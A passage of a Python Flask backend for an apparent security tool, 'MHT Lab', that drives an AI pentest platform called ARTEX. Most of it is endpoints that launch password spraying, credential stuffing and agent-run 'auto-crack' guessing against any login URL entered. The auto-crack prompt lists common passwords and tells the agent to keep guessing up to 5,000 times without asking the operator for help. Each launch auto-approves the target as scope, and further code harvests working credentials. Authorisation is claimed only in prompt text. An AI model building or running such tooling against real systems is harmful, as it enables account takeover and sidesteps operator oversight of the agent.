        "Keep URLs, hostnames, IPs, HTTP methods, status codes, header names, parameter names, "
        "code, inline code spans, placeholders and product names unchanged. "
        "Preserve markdown structure exactly (headings, bullets, bold, inline code, newlines). "
        "Do not add commentary. Reply with ONLY a valid JSON object having exactly the same keys and string values."
        % lang_name
    )
    payload = {
        "model": TRANSLATE_MODEL,
        "temperature": 0,
        "messages": [
            {"role": "system", "content": sys_prompt},
            {"role": "user", "content": json.dumps(todo, ensure_ascii=False)},
        ],
    }
    try:
        r = requests.post(TRANSLATE_BASE_URL + "/chat/completions",
                          headers={"Authorization": "Bearer " + TRANSLATE_API_KEY,
                                   "Content-Type": "application/json"},
                          json=payload, timeout=120)
    except Exception as e:
        return None, "translate request failed: %s" % e
    if r.status_code != 200:
        return None, "translate HTTP %s: %s" % (r.status_code, (r.text or "")[:200])
    try:
        content = r.json()["choices"][0]["message"]["content"]
    except Exception:
        return None, "translate bad response"
    txt = (content or "").strip()
    if txt.startswith("```"):
        txt = re.sub(r"^```[a-zA-Z]*\s*|\s*```$", "", txt).strip()
    parsed = None
    try:
        parsed = json.loads(txt)
    except Exception:
        m = re.search(r"\{.*\}", txt, re.S)
        if m:
            try:
                parsed = json.loads(m.group(0))
            except Exception:
                parsed = None
    if not isinstance(parsed, dict):
        return None, "translate parse failed"
    with _TR_LOCK:
        for k, v in todo.items():
            tr = parsed.get(k)
            if isinstance(tr, str) and tr.strip():
                out[k] = tr
                _TR_CACHE[(target, v)] = tr
            else:
                out[k] = v
        if len(_TR_CACHE) > 600:
            for kk in list(_TR_CACHE.keys())[:150]:
                _TR_CACHE.pop(kk, None)
    return out, ""


class ArtexBridge:
    """Thin client for the ARTEX HTTP API."""

    def __init__(self):
        self.lock = threading.Lock()
        self.token = ARTEX_TOKEN
        self.base = ARTEX_URL
        self.last_error = ""
        self._last_login_try = 0.0
        self._login_block_until = 0.0
        self._login_lock = threading.Lock()

    def _raw(self, method, path, body=None, timeout=None, auth=True):
        headers = {"Accept": "application/json"}
        if body is not None:
            headers["Content-Type"] = "application/json"
        if auth and self.token:
            headers["Authorization"] = "Bearer " + self.token
        try:
            r = requests.request(method, self.base + path, json=body, headers=headers,
                                 timeout=timeout or ARTEX_TIMEOUT, verify=False)
        except Exception as e:
            return 0, {"error": str(e)}
        try:
            data = r.json()
        except Exception:
            data = {"error": (r.text or "")[:300]}
        return r.status_code, data

    def login(self, username=None, password=None):
        u = (username or ARTEX_USER or "ARTEX").strip()
        p = ARTEX_PASSWORD if password is None else password
        if not p:
            return False, "no ARTEX password configured"
        now = time.time()
        if now < self._login_block_until:
            msg = "ARTEX login rate-limited — retrying in %ds" % int(self._login_block_until - now + 1)
            with self.lock:
                self.last_error = msg
            return False, msg
        self._last_login_try = now
        st, data = self._raw("POST", "/api/auth/login", {"username": u, "password": p}, auth=False)
        if st == 200 and data.get("token"):
            with self.lock:
                self.token = data["token"]
                self.last_error = ""
                self._login_block_until = 0.0
            return True, "ok"
        msg = (data or {}).get("error") or ("HTTP %s" % st)
        if st == 429:
            # ARTEX locks the IP for the Retry-After window after too many login
            # attempts; hammering it again only keeps us locked out.
            wait = 120
            m = re.search(r"(\d+)\s*second", str(msg))
            if m:
                wait = min(max(int(m.group(1)), 5), 3600)
            with self.lock:
                self._login_block_until = time.time() + wait
        elif st in (400, 401, 403):
            with self.lock:
                self._login_block_until = time.time() + 15
        with self.lock:
            self.last_error = msg
        return False, msg

    def ensure(self):
        if self.token:
            return True
        if not ARTEX_PASSWORD:
            return False
        with self._login_lock:
            if self.token:
                return True
            if time.time() < self._login_block_until:
                return False
            if time.time() - self._last_login_try < 15:
                return False
            ok, _ = self.login()
            return ok

    def call(self, method, path, body=None, timeout=None):
        self.ensure()
        st, data = self._raw(method, path, body, timeout=timeout)
        if st == 401 and ARTEX_PASSWORD and time.time() >= self._login_block_until:
            with self._login_lock:
                ok, _ = self.login()
            if ok:
                st, data = self._raw(method, path, body, timeout=timeout)
        return st, data


ARTEX = ArtexBridge()


def _artex_status():
    b = ARTEX
    out = {
        "ok": True, "online": False, "base_url": b.base, "public_url": ARTEX_PUBLIC_URL,
        "initialized": None, "authenticated": False, "version": "",
        "llm_configured": None, "engine_mode": "", "error": "",
        "tasks_total": 0, "tasks_active": 0,
    }
    st, ready = b._raw("GET", "/api/ready", auth=False, timeout=2.5)
    if st != 200 or not (isinstance(ready, dict) and ready.get("ready")):
        err = (ready or {}).get("error") if isinstance(ready, dict) else ""
        if st == 0 or "Connection" in str(err) or "refused" in str(err).lower():
            err = "ARTEX unreachable at %s — is the stack running?" % b.base
        out["error"] = err or "ARTEX unreachable"
        return out
    out["online"] = True
    st, auth = b._raw("GET", "/api/auth/status", auth=False, timeout=2.5)
    if st == 200 and isinstance(auth, dict):
        out["initialized"] = bool(auth.get("initialized"))
    if not out["initialized"]:
        out["error"] = "setup required — open the ARTEX console and set the admin password"
        return out
    if not b.ensure():
        out["error"] = b.last_error or "not authenticated — set ARTEX_PASSWORD"
        return out
    st, health = b.call("GET", "/api/health", timeout=3)
    if st != 200 or not isinstance(health, dict) or not health.get("ok"):
        out["error"] = (health or {}).get("error") or ("auth failed (HTTP %s)" % st)
        return out
    out["authenticated"] = True
    out["version"] = health.get("version", "") or ""
    st, stats = b.call("GET", "/api/stats", timeout=3)
    if st == 200 and isinstance(stats, dict):
        out["llm_configured"] = bool(stats.get("llm_configured"))
        out["engine_mode"] = stats.get("engine_mode", "") or ""
    else:
        err = (stats or {}).get("error") if isinstance(stats, dict) else ""
        out["error"] = b.last_error or err or ("ARTEX stats HTTP %s" % st)
    return out


def _artex_tasks():
    st, data = ARTEX.call("GET", "/api/tasks", timeout=6)
    if st != 200 or not isinstance(data, dict):
        return None, (data or {}).get("error") if isinstance(data, dict) else ("HTTP %s" % st)
    out = []
    for t in data.get("tasks") or []:
        f = t.get("findings") or {}
        out.append({
            "id": t.get("id", ""),
            "name": t.get("name") or t.get("description") or ("task " + str(t.get("id", ""))),
            "description": (t.get("description") or "")[:200],
            "goal": (t.get("goal") or "")[:400],
            "status": t.get("status", ""),
            "paused": bool(t.get("paused")),
            "in_flight": t.get("in_flight", 0),
            "goals_total": t.get("goals_total", 0),
            "goals_met": t.get("goals_met", 0),
            "findings": {
                "critical": f.get("critical", 0), "high": f.get("high", 0),
                "medium": f.get("medium", 0), "low": f.get("low", 0),
            },
            "created_at": t.get("created_at", ""),
            "last_activity": t.get("last_activity_unix", 0),
        })
    out.sort(key=lambda x: x.get("last_activity") or 0, reverse=True)
    return {"tasks": out, "active": data.get("active", "")}, ""


_CRED_PATTERNS = [
    # (regex, needs_success_context)
    (re.compile(r"username=([^&\s\"'<>]+)&password=([^&\s\"'<>]+)", re.I), True),
    (re.compile(r"password=([^&\s\"'<>]+)&username=([^&\s\"'<>]+)", re.I), True),
    (re.compile(r"username=([^\s&\"'<>]+)\s+and\s+password=([^\s,.;\"'<>)]+)", re.I), True),
    (re.compile(r"(?<![\w/.])([A-Za-z0-9_.@-]{2,40})\s*/\s*([A-Za-z0-9!@#$%^&*_.\-]{4,64})\s*(?:[-–—:→]+\s*)?(?:returned\s+|gave\s+|with\s+|got\s+)?(?:HTTP\s+)?200\b", re.I), False),
]
_CRED_OK_WORDS = ("200", "success", "welcome", "authenticated", "logged in", "log in", "logout",
                  "accepted", "valid", "set-cookie", "session", "redirect", "မှန်")
_CRED_BAD_WORDS = ("401", "403", "invalid", "incorrect", "wrong", "failed", "failure", "denied",
                   "rejected", "try again", "not match", "unknown user", "unauthorized", "forbidden",
                   "မှား", "မမှန်")


def _extract_creds(text):
    """Pull username/password pairs out of finding text (evidence/summary/report).
    Patterns that do not carry the HTTP status need a success word nearby so that
    failed attempts mentioned in the evidence are not reported as working pairs."""
    out, seen = [], set()
    if not text:
        return out
    for pat, need_ctx in _CRED_PATTERNS:
        for m in pat.finditer(text):
            if need_ctx:
                win = text[max(0, m.start() - 90): m.end() + 170].lower()
                bad = min([win.find(w) for w in _CRED_BAD_WORDS if w in win] or [10 ** 6])
                ok = min([win.find(w) for w in _CRED_OK_WORDS if w in win] or [10 ** 6])
                if ok == 10 ** 6 or bad < ok:
                    continue
            u = unquote_plus(m.group(1)).strip(" \t\r\n'\"`,;")
            p = unquote_plus(m.group(2)).strip(" \t\r\n'\"`,;")
            if not u or not p or len(u) > 64 or len(p) > 128:
                continue
            if u.lower().startswith("http") or "/" in u or " " in u:
                continue
            key = (u.lower(), p)
            if key in seen:
                continue
            seen.add(key)
            why = "evidence ထဲမှာ HTTP 200 နဲ့ တွဲပါတယ်" if not need_ctx else "evidence ထဲမှာ success စာသားနဲ့ တွဲပါတယ်"
            out.append({"user": u, "pass": p, "why": why})
            if len(out) >= 8:
                return out
    return out


_BODY_USER_HINTS = ("username", "user_name", "uname", "userid", "user_id", "user", "login", "email", "account")
_BODY_PASS_HINTS = ("password", "pass_word", "passwd", "pwd", "pass")


def _parse_creds_from_body(text):
    """Extract a username/password pair from a raw request body.
    Handles urlencoded forms (including Yii/Laravel style names such as
    LoginForm[username]=... which arrive percent-encoded), JSON bodies and
    multipart form data."""
    if not text:
        return None
    raw = text[:8000].strip()
    user, pwd = "", ""
    # ---- JSON body ----
    if raw[:1] in "{[":
        try:
            obj = json.loads(raw)
        except Exception:
            obj = None
        if isinstance(obj, dict):
            flat = {}
            for k, v in obj.items():
                if isinstance(v, (str, int, float)):
                    flat[str(k).lower()] = str(v).strip()
            for k, v in flat.items():
                if not v:
                    continue
                if not user and any(t in k for t in _BODY_USER_HINTS) and not any(t in k for t in _BODY_PASS_HINTS):
                    user = v
                elif not pwd and any(t in k for t in _BODY_PASS_HINTS):
                    pwd = v
            if user and pwd:
                return user, pwd
            user, pwd = "", ""
    # ---- form / query string (percent-decoded keys) ----
    for part in re.split(r"[&\n]", raw):
        if "=" not in part:
            continue
        k, v = part.split("=", 1)
        k = unquote_plus(k).strip().lower()
        v = unquote_plus(v).strip()
        if not v or len(v) > 200:
            continue
        if not user and any(t in k for t in _BODY_USER_HINTS) and not any(t in k for t in _BODY_PASS_HINTS):
            user = v
        elif not pwd and any(t in k for t in _BODY_PASS_HINTS):
            pwd = v
    if user and pwd:
        return user, pwd
    # ---- multipart / mixed ----
    dec = unquote_plus(raw)
    mu = re.search(r'name="[^"]*(?:user|login|email|account)[^"]*"[^\r\n]*\r?\n(?:[^\r\n]*\r?\n)*?([^\r\n]+)', dec, re.I)
    mp = re.search(r'name="[^"]*(?:pass|pwd)[^"]*"[^\r\n]*\r?\n(?:[^\r\n]*\r?\n)*?([^\r\n]+)', dec, re.I)
    if mu and mp:
        u2, p2 = mu.group(1).strip(), mp.group(1).strip()
        if u2 and p2 and len(u2) < 200 and len(p2) < 200:
            return u2, p2
    return None


def _login_success(status, body):
    """Decide whether a captured HTTP response proves a successful login."""
    b = body or ""
    low = b.lower()
    try:
        st = int(status)
    except Exception:
        st = 0
    if not (200 <= st < 400):
        return False, "HTTP %s" % st
    if st >= 300:
        return True, "login redirect ပြန်တယ် · HTTP %s" % st
    if _has_pw_input(b):
        return False, "login form ပြန်ပါလာတယ် · HTTP %s" % st
    hit = next((w for w in _CRED_OK_WORDS if w in low), "")
    bad = next((w for w in _CRED_BAD_WORDS if w in low), "")
    if bad and not hit:
        return False, 'error စာသား "%s" ပါတယ် · HTTP %s' % (bad, st)
    if hit:
        return True, 'response မှာ "%s" ပါတယ် · HTTP %s' % (hit, st)
    return True, "login form / error စာသားမပါ · HTTP %s" % st


_CREDS_CACHE = {}   # fid -> (ts, creds list)
_CREDS_TTL = 120


def _proof_creds(fid, binds=None):
    """Credential pairs confirmed by the finding's own bound proof traffic."""
    key = str(fid)
    now = time.time()
    if key in _CREDS_CACHE and now - _CREDS_CACHE[key][0] < _CREDS_TTL:
        return _CREDS_CACHE[key][1]
    if binds is None:
        st, data = ARTEX.call("GET", "/api/exploration/findings/%s/traffic" % requests.utils.quote(key, safe=""), timeout=8)
        if st != 200 or not isinstance(data, dict):
            return []
        binds = data.get("bindings") or []
    out, seen = [], set()
    for b in (binds or [])[:24]:
        s = b.get("snapshot") or {}
        if (s.get("method") or "").upper() not in ("POST", "PUT"):
            continue
        try:
            status = int(s.get("status"))
        except Exception:
            continue
        if not (200 <= status < 400):
            continue
        bid = b.get("id")
        st, d = ARTEX.call("GET", "/api/exploration/findings/%s/traffic/%s" % (
            requests.utils.quote(key, safe=""), requests.utils.quote(str(bid), safe="")), timeout=8)
        if st != 200 or not isinstance(d, dict):
            continue
        pair = _parse_creds_from_body(((d.get("request") or {}).get("content") or ""))
        if not pair:
            continue
        ok, why = _login_success(status, ((d.get("response") or {}).get("content") or ""))
        if not ok:
            continue
        u, p = pair
        if (u.lower(), p) in seen:
            continue
        seen.add((u.lower(), p))
        out.append({"user": u, "pass": p, "why": why, "status": status,
                    "binding": bid, "url": s.get("url", "")})
        if len(out) >= 8:
            break
    _CREDS_CACHE[key] = (now, out)
    return out


def _creds_for_finding(f, binds=None):
    """Working credentials for a finding: bound proof traffic first, text extraction as fallback."""
    text = " ".join([f.get("summary") or "", f.get("evidence") or "", f.get("report") or ""])
    fid = f.get("finding_id") or f.get("id") or ""
    authy = bool(re.search(r"credential|password|login|log in|auth|session|username|sign.?in", text, re.I))
    if fid and (authy or binds is not None):
        try:
            pc = _proof_creds(fid, binds)
        except Exception:
            pc = []
        if pc:
            return pc
    return _extract_creds(text)


def _artex_findings(task_id=""):
    path = "/api/exploration/findings"
    if task_id:
        path += "?task=" + requests.utils.quote(str(task_id), safe="")
    st, data = ARTEX.call("GET", path, timeout=8)
    if st != 200:
        return None, (data or {}).get("error") if isinstance(data, dict) else ("HTTP %s" % st)
    items = data if isinstance(data, list) else ((data or {}).get("items") or [])
    out = []
    for f in items[:200]:
        assets = []
        for a in f.get("assets") or []:
            if isinstance(a, dict):
                assets.append(a.get("value") or a.get("url") or a.get("host") or a.get("name") or "")
        out.append({
            "id": f.get("finding_id") or f.get("id", ""),
            "name": f.get("name") or f.get("vulnclass") or "finding",
            "vulnclass": f.get("vulnclass", ""),
            "severity": (f.get("severity") or "").lower(),
            "status": f.get("status", ""),
            "summary": (f.get("summary") or "")[:300],
            "task_id": f.get("task_id", ""),
            "assets": [a for a in assets if a][:4],
            "creds": _creds_for_finding(f),
        })
    return out, ""


@app.route("/api/artex/status")
def api_artex_status():
    return jsonify(_artex_status())


@app.route("/api/artex/overview")
def api_artex_overview():
    status = _artex_status()
    out = {"ok": True, "status": status, "tasks": [], "findings": [], "errors": []}
    if not status.get("authenticated"):
        return jsonify(out)
    task_id = (request.args.get("task") or "").strip()
    tasks, terr = _artex_tasks()
    if tasks is None:
        out["errors"].append(terr or "task list failed")
    else:
        out["tasks"] = tasks.get("tasks") or []
        out["active_task"] = tasks.get("active", "")
    findings, ferr = _artex_findings(task_id)
    if findings is None:
        out["errors"].append(ferr or "findings failed")
    else:
        out["findings"] = findings
    return jsonify(out)


@app.route("/api/artex/login", methods=["POST"])
def api_artex_login():
    cfg = request.json or {}
    pw = cfg.get("password")
    ok, msg = ARTEX.login(cfg.get("username") or None, pw if pw else None)
    if not ok:
        return jsonify({"ok": False, "error": msg}), 401
    return jsonify({"ok": True})


@app.route("/api/artex/tasks", methods=["GET"])
def api_artex_tasks():
    data, err = _artex_tasks()
    if data is None:
        return jsonify({"ok": False, "error": err or "artex error", "tasks": []}), 502
    data["ok"] = True
    return jsonify(data)


@app.route("/api/artex/tasks", methods=["POST"])
def api_artex_task_create():
    cfg = request.json or {}
    url = (cfg.get("url") or "").strip()
    if not url:
        return jsonify({"ok": False, "error": "target url required"}), 400
    parsed = urlparse(url if "://" in url else "http://" + url)
    host = parsed.netloc or url
    name = (cfg.get("name") or "").strip() or ("MHT Lab · " + host)
    goal = (cfg.get("goal") or "").strip()
    if not goal:
        goal = (
            "Perform an authorised security assessment of %s. Map the attack surface, "
            "identify exploitable vulnerabilities and misconfigurations with captured "
            "evidence, and report concrete remediation steps. Stay within this single "
            "target scope and do not touch any other host." % url
        )
    description = (cfg.get("description") or "").strip() or (
        "Authorised assessment of %s launched from MHT Lab." % url
    )
    body = {
        "name": name,
        "description": description,
        "goal": goal,
        "timeout_seconds": int(cfg.get("timeout_seconds") or 0),
    }
    if cfg.get("seed_first_intent"):
        body["seed_first_intent"] = True
    if cfg.get("target_gate"):
        body["target_gate"] = True
    if cfg.get("llm_profile_id"):
        try:
            body["llm_profile_id"] = int(cfg["llm_profile_id"])
        except Exception:
            pass
    st, data = ARTEX.call("POST", "/api/tasks", body, timeout=20)
    if st not in (200, 201):
        msg = (data or {}).get("error") if isinstance(data, dict) else None
        return jsonify({"ok": False, "error": msg or ("ARTEX HTTP %s" % st)}), 502
    # The target typed into MHT Lab is the operator-approved scope: without
    # this ARTEX's agent adds the host as an unapproved agent scope and every
    # sandbox tool call fails with "egress denied: IP ... is not in task scope".
    tid = (data or {}).get("id") if isinstance(data, dict) else None
    scope_ok, scope_err = _artex_approve_scope(tid, parsed)
    out = {"ok": True, "task": data}
    if not scope_ok:
        out["scope_warning"] = "ARTEX scope approve failed: %s" % (scope_err or "unknown")
    return jsonify(out)


def _artex_approve_scope(tid, parsed):
    """Register the MHT Lab target host as operator-approved scope so the ARTEX
    sandbox egress proxy allows the worker to reach it. ARTEX only accepts the
    kinds company/root_domain/subdomain/ip/cidr/icp/keyword/app — a hostname
    must go in as root_domain (or subdomain), never "domain"."""
    scope_host = (parsed.hostname or "").strip()
    if not (tid and scope_host):
        return True, ""
    try:
        ipaddress.ip_address(scope_host)
        kind, value = "ip", scope_host
    except ValueError:
        kind, value = "root_domain", scope_host
    last_err = ""
    for k, v in ((kind, value), ("subdomain", scope_host)):
        try:
            st, data = ARTEX.call("POST", "/api/tasks/%s/scope" % requests.utils.quote(str(tid), safe=""),
                                  {"kind": k, "value": v,
                                   "reason": "MHT Lab target URL approved by operator"}, timeout=10)
        except Exception as e:
            last_err = str(e)
            continue
        if st == 200:
            return True, ""
        last_err = ((data or {}).get("error") if isinstance(data, dict) else "") or ("HTTP %s" % st)
    try:
        print("[mhtlab] artix scope approve failed task=%s host=%s: %s" % (tid, scope_host, last_err), flush=True)
    except Exception:
        pass
    return False, last_err


@app.route("/api/artex/spray", methods=["POST"])
def api_artex_spray():
    """Launch an ARTEX task that runs a credential spray against a login URL."""
    cfg = request.json or {}
    url = (cfg.get("url") or "").strip()
    if not url:
        return jsonify({"ok": False, "error": "login url required"}), 400
    users = [u.strip() for u in (cfg.get("usernames") or "").splitlines() if u.strip()]
    pwds = [p.strip() for p in (cfg.get("passwords") or "").splitlines() if p.strip()]
    if not users or not pwds:
        return jsonify({"ok": False, "error": "need at least one username and one password"}), 400
    parsed = urlparse(url if "://" in url else "http://" + url)
    host = parsed.netloc or url
    bf_mode = cfg.get("bf_mode") or "spray"
    strategy = {
        "spray": "password spray — try one password across every username before moving to the next password",
        "dictionary": "dictionary — try every password for every username",
        "stuffing": "credential stuffing — try the username/password pairs in order",
    }.get(bf_mode, "password spray — one password across every username")
    try:
        delay = max(0.0, float(cfg.get("delay") or 0))
    except Exception:
        delay = 0.0
    marker = (cfg.get("success_marker") or "").strip()
    uf = (cfg.get("user_field") or "").strip() or "auto-detect from the login form"
    pf = (cfg.get("pass_field") or "").strip() or "auto-detect from the login form"
    try:
        timeout_s = int(cfg.get("timeout_seconds") or 0)
    except Exception:
        timeout_s = 0

    body = {
        "name": "MHT Lab spray · " + host,
        "description": "Authorised credential spray against %s launched from MHT Lab." % url,
        "goal": (
            "Perform an authorised credential-strength test (%s) against the login endpoint %s.\n"
            "Usernames (%d): %s\nPasswords (%d): %s\n"
            "Login form: user field = %s, password field = %s.\n"
            "Success detection: %s\n"
            "Throttle: wait %ss between attempts; never exceed 5 requests/second.\n"
            "Run the whole spray from one sandbox script (curl or python3 urllib) instead of one tool call per attempt. "
            "The sandbox has no direct network: curl/urllib honor HTTP(S)_PROXY, Python `requests` is NOT installed, "
            "and raw sockets fail. Do not ask the operator for help.\n"
            "If a valid credential pair is found, record it as ONE finding linked to the target asset (asset_ids) with the HTTP request/response evidence and its bound traffic_refs; from then on skip that account completely — do not try any remaining passwords for the same username — and move on to the next username. "
            "In the finding summary and evidence, explicitly state the exact username and the exact password of every pair that succeeded (write each as username / password followed by the HTTP status and the proof marker), and list the failed pairs separately with their status so the operator can tell real hits from errors. "
            "Record at most one finding for the whole spray. Stay strictly within %s; do not test other hosts or other attack classes."
            % (
                strategy, url,
                len(users), ", ".join(users[:60]),
                len(pwds), ", ".join(pwds[:60]),
                uf, pf,
                ('the login response contains the success marker "%s" or otherwise proves a logged-in session' % marker)
                if marker else "a logged-in session / redirect / different response from failed attempts",
                delay, parsed.hostname or host,
            )
        ),
        "timeout_seconds": timeout_s,
    }
    st, data = ARTEX.call("POST", "/api/tasks", body, timeout=20)
    if st not in (200, 201):
        msg = (data or {}).get("error") if isinstance(data, dict) else None
        return jsonify({"ok": False, "error": msg or ("ARTEX HTTP %s" % st)}), 502
    tid = (data or {}).get("id") if isinstance(data, dict) else None
    scope_ok, scope_err = _artex_approve_scope(tid, parsed)
    out = {"ok": True, "task": data}
    if not scope_ok:
        out["scope_warning"] = "ARTEX scope approve failed: %s" % (scope_err or "unknown")
    return jsonify(out)


@app.route("/api/artex/autocrack", methods=["POST"])
def api_artex_autocrack():
    """ARTEX invents candidate usernames/passwords itself and keeps guessing until one works."""
    cfg = request.json or {}
    url = (cfg.get("url") or "").strip()
    if not url:
        return jsonify({"ok": False, "error": "login url required"}), 400
    parsed = urlparse(url if "://" in url else "http://" + url)
    host = parsed.netloc or url
    seeds_u = [u.strip() for u in (cfg.get("usernames") or "").splitlines() if u.strip()][:120]
    seeds_p = [p.strip() for p in (cfg.get("passwords") or "").splitlines() if p.strip()][:120]
    hint = (cfg.get("hint") or "").strip()[:1200]
    try:
        delay = max(0.0, float(cfg.get("delay") or 0))
    except Exception:
        delay = 0.0
    marker = (cfg.get("success_marker") or "").strip()
    uf = (cfg.get("user_field") or "").strip() or "auto-detect from the login form"
    pf = (cfg.get("pass_field") or "").strip() or "auto-detect from the login form"
    try:
        max_guesses = int(cfg.get("max_guesses") or 0) or 1200
    except Exception:
        max_guesses = 1200
    max_guesses = max(20, min(5000, max_guesses))
    try:
        timeout_s = int(cfg.get("timeout_seconds") or 0) or 900
    except Exception:
        timeout_s = 900

    if seeds_u:
        user_block = (
            "Operator-supplied usernames (%d) — these are REAL accounts and ALL of them must be tested; "
            "do not skip any of them, and test ONLY these usernames: %s.\n"
            % (len(seeds_u), ", ".join(seeds_u))
        )
    else:
        user_block = (
            "Usernames: invent them yourself — common defaults (admin, administrator, root, user, test, guest, demo, manager, staff) "
            "plus any username visible on the page, the site/company/domain name, and the operator hints.\n"
        )
    pwd_seed = ("Operator password seeds (try these too, plus simple variations): %s.\n" % ", ".join(seeds_p)) if seeds_p else ""
    hint_line = ("Operator context hints (use them to derive likely passwords/usernames): %s\n" % hint) if hint else ""

    goal = (
        "Perform an authorised weak-credential discovery test against the login endpoint %s.\n"
        "%s%s%s"
        "Login form: user field = %s, password field = %s.\n"
        "Method: start with a read-only GET of the login page (load the form — the platform requires a GET baseline before state-changing requests) and study it — form fields, CSRF token, HTML/JS/comments, visible usernames, product/company name, error messages.\n"
        "Password candidates: generate the password list YOURSELF (the operator did not supply one): common defaults first (123456, 12345678, password, Password1, Password123, admin, admin123, admin@123, Admin@123, P@ssw0rd, 123456789, 111111, abc123, qwerty, iloveyou, welcome, 1q2w3e4r, 123123, 654321, 888888, 000000, letmein, master, secret, passw0rd, test, guest, changeme, 12345, 1234, 1234567, 112233, 1qaz2wsx), then target-derived guesses (site/company/domain/owner words + years 2020-2026 + digits 123/1234/1 + suffixes !, @, #, ., _ — e.g. <name>2026!, <Name>@123, <name>123), then variations of any operator password seeds and hints. For each username in your username list, try the passwords in order until one works.\n"
        "Keep going: do NOT stop after 80 attempts while usernames remain untested — send up to %d login attempts in total for this task (increase the script's loop/batch size and run it in chunks if needed). Run the attempts from ONE sandbox script (curl or python3 urllib) — the sandbox has no direct network: curl/urllib honor HTTP(S)_PROXY, Python `requests` is NOT installed, raw sockets fail. Do not ask the operator for help.\n"
        "Throttle: wait %ss between attempts; never exceed 5 requests/second; if the server answers 429 or 503, slow down and retry that attempt later.\n"
        "Success detection: %s.\n"
        "Skip solved accounts: as soon as one password succeeds for a username, stop testing that username and move on to the next username.\n"
        "Record exactly ONE finding linked to the target asset (asset_ids) with the HTTP request/response evidence and its bound traffic_refs. "
        "In the finding summary and evidence, explicitly state the exact username and the exact password of every pair that succeeded (write each as username / password followed by the HTTP status and the proof marker), say how many guesses were tried per username, and how many failed. "
        "If no guess succeeds after ALL usernames have been tested with your password list (or the %d-attempt cap is reached), record ONE finding stating that no weak credentials were found in N attempts, linked to the asset with traffic_refs for the baseline GET and a few representative failed logins, then stop. "
        "Record at most one finding. Stay strictly within %s; do not test other hosts or other attack classes."
        % (
            url, user_block, pwd_seed, hint_line, uf, pf, max_guesses, delay,
            ('the login response contains the success marker "%s" or otherwise proves a logged-in session' % marker)
            if marker else "a logged-in session / redirect / different response from failed attempts",
            max_guesses, parsed.hostname or host,
        )
    )
    body = {
        "name": "MHT Lab auto-crack · " + host,
        "description": "Authorised credential guessing (agent-generated candidates) against %s launched from MHT Lab." % url,
        "goal": goal,
        "timeout_seconds": timeout_s,
    }
    st, data = ARTEX.call("POST", "/api/tasks", body, timeout=20)
    if st not in (200, 201):
        msg = (data or {}).get("error") if isinstance(data, dict) else None
        return jsonify({"ok": False, "error": msg or ("ARTEX HTTP %s" % st)}), 502
    tid = (data or {}).get("id") if isinstance(data, dict) else None
    scope_ok, scope_err = _artex_approve_scope(tid, parsed)
    out = {"ok": True, "task": data}
    if not scope_ok:
        out["scope_warning"] = "ARTEX scope approve failed: %s" % (scope_err or "unknown")
    return jsonify(out)


@app.route("/api/artex/verify", methods=["POST"])
def api_artex_verify():
    """Hand local-engine credential hits to ARTEX for independent verification + finding."""
    cfg = request.json or {}
    url = (cfg.get("url") or "").strip()
    if not url:
        return jsonify({"ok": False, "error": "login url required"}), 400
    hits = cfg.get("hits") or []
    if not isinstance(hits, list):
        return jsonify({"ok": False, "error": "hits must be a list"}), 400
    pairs = []
    for h in hits:
        if not isinstance(h, dict):
            continue
        u = str(h.get("user") or "").strip()
        p = str(h.get("pass") or "").strip()
        if u and p:
            pairs.append((u, p, str(h.get("note") or "").strip()))
    pairs = pairs[:30]
    if not pairs:
        return jsonify({"ok": False, "error": "no local-engine hits to verify"}), 400
    parsed = urlparse(url if "://" in url else "http://" + url)
    host = parsed.netloc or url
    marker = (cfg.get("success_marker") or "").strip()
    uf = (cfg.get("user_field") or "").strip() or "auto-detect from the login form"
    pf = (cfg.get("pass_field") or "").strip() or "auto-detect from the login form"
    try:
        timeout_s = int(cfg.get("timeout_seconds") or 0)
    except Exception:
        timeout_s = 0
    if timeout_s <= 0:
        timeout_s = 240
    listing = ", ".join("%s / %s%s" % (u, p, (" (local engine: %s)" % n) if n else "") for u, p, n in pairs)
    body = {
        "name": "MHT Lab verify · " + host,
        "description": "Verify local-engine credential hits against %s via ARTEX." % url,
        "goal": (
            "Verify the credential pairs that MHT Lab's fast local engine already reported as valid for the login endpoint %s.\n"
            "Reported working pairs (%d): %s\n"
            "Login form: user field = %s, password field = %s.\n"
            "Success detection: %s\n"
            "Start with a read-only GET of the login page (load the form — the platform requires a GET baseline before state-changing requests), "
            "then for EACH reported pair send a real login POST request from the sandbox "
            "(curl or python3 urllib — Python `requests` is NOT installed, raw sockets fail, curl/urllib honor HTTP(S)_PROXY) "
            "to confirm the pair actually authenticates. Then record exactly one finding summarising which pairs succeeded and which failed, "
            "linked to the target asset (asset_ids) with the HTTP request/response evidence and its bound traffic_refs. "
            "In the finding summary and evidence, explicitly state the exact username and the exact password of every pair that succeeded (write each as username / password followed by the HTTP status and the proof marker), and list the failed pairs separately with their status. "
            "Do not re-run the whole username/password list — only test the reported pairs. "
            "Do not ask the operator for help. Stay strictly within %s; do not test other hosts or other attack classes."
            % (
                url, len(pairs), listing, uf, pf,
                ('the login response contains the success marker "%s" or otherwise proves a logged-in session' % marker)
                if marker else "a logged-in session / redirect / different response from failed attempts",
                parsed.hostname or host,
            )
        ),
        "timeout_seconds": timeout_s,
    }
    st, data = ARTEX.call("POST", "/api/tasks", body, timeout=20)
    if st not in (200, 201):
        msg = (data or {}).get("error") if isinstance(data, dict) else None
        return jsonify({"ok": False, "error": msg or ("ARTEX HTTP %s" % st)}), 502
    tid = (data or {}).get("id") if isinstance(data, dict) else None
    scope_ok, scope_err = _artex_approve_scope(tid, parsed)
    out = {"ok": True, "task": data}
    if not scope_ok:
        out["scope_warning"] = "ARTEX scope approve failed: %s" % (scope_err or "unknown")
    return jsonify(out)


@app.route("/api/artex/tasks/<tid>")
def api_artex_task_detail(tid):
    st, data = ARTEX.call("GET", "/api/tasks/" + requests.utils.quote(str(tid), safe=""), timeout=8)
    if st != 200:
        msg = (data or {}).get("error") if isinstance(data, dict) else None
        return jsonify({"ok": False, "error": msg or ("ARTEX HTTP %s" % st)}), 502
    return jsonify({"ok": True, "task": data})


@app.route("/api/artex/tasks/<tid>/control", methods=["POST"])
def api_artex_task_control(tid):
    cfg = request.json or {}
    action = cfg.get("action", "")
    if action not in ("pause", "resume"):
        return jsonify({"ok": False, "error": "action must be pause|resume"}), 400
    st, data = ARTEX.call("POST", "/api/tasks/%s/control" % requests.utils.quote(str(tid), safe=""),
                          {"action": action}, timeout=10)
    if st != 200:
        msg = (data or {}).get("error") if isinstance(data, dict) else None
        return jsonify({"ok": False, "error": msg or ("ARTEX HTTP %s" % st)}), 502
    return jsonify({"ok": True, "result": data})


